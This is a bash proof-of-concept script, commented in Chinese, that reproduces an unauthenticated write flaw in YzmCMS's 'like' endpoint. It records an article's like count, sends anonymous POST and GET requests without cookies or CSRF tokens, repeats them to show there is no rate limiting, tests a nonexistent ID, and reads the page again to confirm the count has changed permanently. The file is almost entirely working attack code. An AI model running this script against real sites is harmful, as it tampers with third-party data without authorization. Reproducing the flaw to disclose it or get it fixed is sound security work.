#!/usr/bin/env bash
# YzmCMS 前台点赞接口未鉴权写入（Un-auth Write / 业务逻辑完整性）复现脚本
# 用法: ./yzmcms-digg-unauth-write.sh http://TARGET <栏目/分类> <id> [modelid]
#   例: ./yzmcms-digg-unauth-write.sh http://TARGET Caipu/jiachangcai 4780 1
# 判据: 匿名 POST /index/digg/init.html 返回 {"status":1,"message":N} 且 N 递增，
#       回读详情页「喜欢」计数随之变化（持久化不可逆）
set -u
T="${1:?usage: $0 http://TARGET <栏目/分类> <id> [modelid]}"
CAT="${2:?usage: $0 http://TARGET <栏目/分类> <id> [modelid]}"
ID="${3:?usage: $0 http://TARGET <栏目/分类> <id> [modelid]}"
MID="${4:-1}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
PAGE="$T/$CAT/$ID.html"
DIGG="$T/index/digg/init.html"

echo "=== [1] 基线：详情页点赞计数 + 响应体积 ==="
curl -s -A "$UA" "$PAGE" -o before.html
wc -c before.html
grep -oE '[0-9]+[[:space:]]*喜欢' before.html | head -3

echo "=== [2] 零凭据单次写入（无 Cookie / 无 CSRF） ==="
curl -s -A "$UA" -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
     --data "modelid=$MID&id=$ID&digg=1" "$DIGG"; echo

echo "=== [3] 连打 5 次：message 应递增（证明无频控/无一次性约束） ==="
for i in $(seq 1 5); do
  curl -s -A "$UA" -X POST --data "modelid=$MID&id=$ID&digg=1" "$DIGG"; echo
  sleep 0.3
done

echo "=== [4] GET 方式亦可用（证明连 HTTP method 都不约束） ==="
curl -s -A "$UA" "$DIGG?modelid=$MID&id=$ID&digg=1"; echo

echo "=== [5] 不存在的 ID 仍返回成功（无对象存在性校验） ==="
curl -s -A "$UA" -X POST --data "modelid=$MID&id=999999&digg=1" "$DIGG"; echo

echo "=== [6] 回读：计数应已持久化变化（体积也应变化） ==="
curl -s -A "$UA" "$PAGE" -o after.html
wc -c after.html
grep -oE '[0-9]+[[:space:]]*喜欢' after.html | head -3